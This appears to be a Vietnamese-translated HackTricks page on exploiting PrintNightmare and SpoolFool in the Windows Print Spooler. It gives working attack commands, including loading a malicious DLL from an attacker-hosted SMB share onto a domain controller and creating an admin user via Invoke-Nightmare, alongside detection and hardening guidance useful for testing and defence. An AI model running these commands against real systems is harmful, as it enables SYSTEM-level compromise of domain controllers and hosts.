# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE trong Windows Print Spooler)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare là tên gọi chung cho một nhóm lỗ hổng trong dịch vụ **Print Spooler** của Windows, cho phép **thực thi mã tùy ý với quyền SYSTEM** và, khi có thể truy cập spooler qua RPC, **thực thi mã từ xa (RCE) trên bộ điều khiển miền và máy chủ tệp**. Các CVE bị khai thác nhiều nhất là **CVE-2021-1675** (ban đầu được phân loại là LPE) và **CVE-2021-34527** (RCE toàn phần). Các vấn đề xuất hiện sau đó, chẳng hạn như **CVE-2021-34481 (“Point & Print”)** và **CVE-2022-21999 (“SpoolFool”)** , cho thấy bề mặt tấn công vẫn chưa được khắc phục triệt để.

Nếu bạn đang tìm hiểu về **ép buộc xác thực / chuyển tiếp** qua spooler thay vì **RCE/LPE dựa trên trình điều khiển**, hãy xem [trang khác này về việc lạm dụng ép buộc máy in](printers-spooler-service-abuse.md). Trang này tập trung vào **tải trình điều khiển / DLL với quyền SYSTEM**.

Đối với lỗi tràn heap **liệt kê biểu mẫu** riêng biệt và giới hạn khả năng tiếp cận trong tiến trình đòi hỏi quyền quản trị viên cùng `SeDebugPrivilege`, xem [độ dài đầu ra do bên gọi khai báo và các chuỗi được đóng gói ngược](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Các thành phần dễ bị tấn công và CVE

| Năm | CVE | Tên ngắn | Nguyên thủy khai thác | Ghi chú |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“Ác mộng in ấn #1”|LPE|Đã được vá trong bản cập nhật tích lũy tháng 6 năm 2021 nhưng bị vượt qua bằng CVE-2021-34527|
|2021|CVE-2021-34527|“Ác mộng in ấn”|RCE/LPE|`AddPrinterDriverEx` cho phép người dùng đã xác thực tải DLL trình điều khiển từ một thư mục chia sẻ từ xa; sau tháng 8 năm 2021, thao tác này thường yêu cầu chính sách Point & Print bị nới lỏng|
|2021|CVE-2021-34481|“Trỏ & In”|LPE|Người dùng không phải quản trị viên cài đặt trình điều khiển chưa ký|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Tạo thư mục tùy ý → cài cắm DLL – vẫn hoạt động sau các bản vá năm 2021|

Tất cả đều khai thác một trong các **phương thức RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) hoặc các mối quan hệ tin cậy bên trong **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Kỹ thuật khai thác

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Chiếm quyền Bộ điều khiển miền từ xa (CVE-2021-34527)

Người dùng miền đã xác thực nhưng **không có đặc quyền** có thể chạy DLL tùy ý với quyền **NT AUTHORITY\SYSTEM** trên máy chủ bộ đệm in từ xa (thường là DC) bằng cách:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Các PoC phổ biến gồm **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) và các mô-đun `misc::printnightmare / lsa::addsid` của Benjamin Delpy trong **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Leo thang đặc quyền cục bộ (mọi phiên bản Windows được hỗ trợ, 2021-2024)

Có thể gọi cùng API này **cục bộ** để tải trình điều khiển từ `C:\Windows\System32\spool\drivers\x64\3\` và đạt được đặc quyền SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Phân loại sự cố trên các máy chủ đã vá hiện nay

Trên máy chủ đã cập nhật đầy đủ, các PoC PrintNightmare công khai thường thất bại vì Windows hiện mặc định chỉ cho phép **quản trị viên** cài đặt trình điều khiển máy in (`RestrictDriverInstallationToAdministrators=1` kể từ ngày 10 tháng 8 năm 2021). Trước khi thử khai thác mục tiêu, trước tiên hãy kiểm tra xem môi trường có hoàn nguyên thay đổi an toàn này để hỗ trợ triển khai máy in cũ hay không:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Hai giá trị yếu đáng chú ý nhất thường là:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Từ Linux, hãy nhanh chóng xác nhận rằng mục tiêu cung cấp các giao diện RPC in liên quan trước khi chạy PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Một số công cụ công khai mới hơn cũng cung cấp quy trình **kiểm tra/liệt kê** an toàn hơn trước khi gửi DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Nếu nhận được `RPC_E_ACCESS_DENIED` (`0x8001011b`) khi là người dùng có ít đặc quyền, thì thường là bạn đang gặp cấu hình mặc định sau năm 2021 chứ không phải lỗi truyền tải.

> Trên Windows 11 22H2+ và các bản dựng máy khách mới hơn, tính năng in từ xa mặc định dùng **RPC qua TCP** , còn **RPC qua named pipe** (`\PIPE\spoolss`) bị tắt trừ khi được bật lại rõ ràng. Một số PoC cũ và ghi chú phòng thí nghiệm vẫn giả định rằng có thể truy cập named pipe.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Lạm dụng Package Point & Print trên các mạng “đã vá”

Nhiều môi trường doanh nghiệp vẫn **dễ bị tấn công do chính sách** sau các bản vá ban đầu năm 2021, vì quy trình của bộ phận hỗ trợ hoặc máy chủ in vẫn yêu cầu người dùng không phải quản trị viên cài đặt/cập nhật trình điều khiển. Trên thực tế, quy trình tấn công trở thành:

- Nếu lời nhắc bảo mật bị tắt hoàn toàn, **PrintNightmare kiểu cổ điển với DLL tùy ý** vẫn là con đường ngắn nhất.
- Nếu bật `Only use Package Point and Print`, thường cần chuyển sang quy trình dùng **trình điều khiển đã ký, hỗ trợ gói** thay vì thả DLL thô.<sup>[[3]](#references)</sup>
- Nghiên cứu năm 2024 cho thấy **`Package Point and Print - Approved servers` tự nó không phải là ranh giới tin cậy vững chắc**: nếu kẻ tấn công có thể giả mạo hoặc chiếm quyền phân giải tên của một máy chủ in được phê duyệt, nạn nhân vẫn có thể bị chuyển hướng đến máy chủ độc hại vượt qua các bước kiểm tra chính sách.<sup>[[4]](#references)</sup>
- Ngay cả việc kết hợp tăng cường bảo vệ UNC với ép buộc dùng RPC qua SMB cũng có thể thiếu ổn định vì các máy khách hiện đại có thể **chuyển về RPC qua TCP**.<sup>[[4]](#references)</sup>

Đây là lý do các cuộc khai thác kiểu PrintNightmare hiện đại thường tập trung vào việc **lạm dụng chính sách triển khai máy in trong doanh nghiệp** hơn là phát lại nguyên trạng PoC ban đầu năm 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – vượt qua các bản sửa lỗi năm 2021

Các bản vá năm 2021 của Microsoft đã chặn việc tải trình điều khiển từ xa nhưng **không củng cố quyền thư mục**. SpoolFool lạm dụng tham số `SpoolDirectory` để tạo một thư mục tùy ý bên dưới `C:\Windows\System32\spool\drivers\`, thả vào đó một DLL tải trọng và buộc dịch vụ bộ đệm in tải DLL này:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Khai thác này hoạt động trên Windows 7 → Windows 11 và Server 2012R2 → 2022 đã cài đầy đủ bản vá, trước các bản cập nhật tháng 2 năm 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Phát hiện và truy tìm

* **Nhật ký PrintService** – bật kênh *Microsoft-Windows-PrintService/Operational* và theo dõi **Sự kiện ID 316** (thêm/cập nhật trình điều khiển, thường bao gồm tên DLL) đối với cả lần thử thành công lẫn thất bại. Kết hợp với **Sự kiện ID 808/811** để phát hiện lỗi tải mô-đun/trình điều khiển đáng ngờ của dịch vụ bộ đệm in.
* **Sysmon** – `Event ID 7` (Tải ảnh) hoặc `11/23` (Ghi/xóa tệp) bên trong `C:\Windows\System32\spool\drivers\*` khi tiến trình cha là **spoolsv.exe**.
* **Chuỗi tiến trình** – phát cảnh báo bất cứ khi nào **spoolsv.exe** khởi chạy `cmd.exe`, `rundll32.exe`, PowerShell hoặc bất kỳ tiến trình con không có chữ ký nào khác thường.
* **Dữ liệu đo từ xa mạng** – các lượt truy xuất SMB bất ngờ từ `spoolsv.exe` đến các thư mục chia sẻ do kẻ tấn công kiểm soát, hoặc lưu lượng RPC máy in bất thường từ các máy chủ không nên hoạt động như máy chủ in, đều là những dấu hiệu có giá trị cao.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Giảm thiểu và củng cố bảo mật

1. **Vá lỗi!** – Cài đặt bản cập nhật tích lũy mới nhất trên mọi máy chủ Windows có cài dịch vụ Print Spooler.
2. **Tắt dịch vụ bộ đệm in ở nơi không cần thiết**, đặc biệt là trên Bộ điều khiển miền:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Chặn kết nối từ xa** nhưng vẫn cho phép in cục bộ – Chính sách Nhóm: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Chỉ cho phép quản trị viên sử dụng Point & Print** bằng cách đặt:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Hướng dẫn chi tiết trong Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Nếu yêu cầu nghiệp vụ buộc phải đặt `RestrictDriverInstallationToAdministrators=0`, hãy xem mọi chính sách máy in khác chỉ là **biện pháp giảm thiểu một phần**. Tối thiểu, hãy ưu tiên **trình điều khiển tương thích với gói**, bật **Chỉ sử dụng Point and Print theo gói** và giới hạn **Point and Print theo gói - Máy chủ được phê duyệt** vào các máy chủ in cụ thể trong rừng miền.<sup>[[3]](#references)</sup>
6. **Không hoàn tác quyền riêng tư RPC của máy in** chỉ để khắc phục lỗi ánh xạ máy in. Các môi trường đặt `RpcAuthnLevelPrivacyEnabled=0` đang vô hiệu hóa biện pháp củng cố được bổ sung để khắc phục **CVE-2021-1678** và thường cần được xem xét kỹ hơn trong quá trình đánh giá bảo mật.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Nghiên cứu/công cụ liên quan

* Các mô-đun [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – triển khai Impacket tiêu chuẩn với các chế độ `-check`, `-list` và `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – trình bao bọc tích hợp phân phối SMB, hỗ trợ nhiều mục tiêu và cả hai chế độ `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – lạm dụng trình điều khiển máy in dễ bị tấn công do bạn cung cấp thông qua Point & Print theo gói
* Khai thác SpoolFool & bài phân tích
* Bản vá vi mô 0patch cho SpoolFool và các lỗi spooler khác

Nếu bạn muốn **ép buộc xác thực** thông qua spooler thay vì tải trình điều khiển, hãy chuyển đến [lạm dụng dịch vụ bộ đệm máy in](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Microsoft – KB5005652: Quản lý hành vi cài đặt trình điều khiển mặc định mới của Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool: Lỗ hổng CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Hướng dẫn thực tế về PrintNightmare năm 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare vẫn chưa kết thúc](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Khai thác kỹ thuật đảo ngược ER 11 (PDF nghiên cứu đầy đủ)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
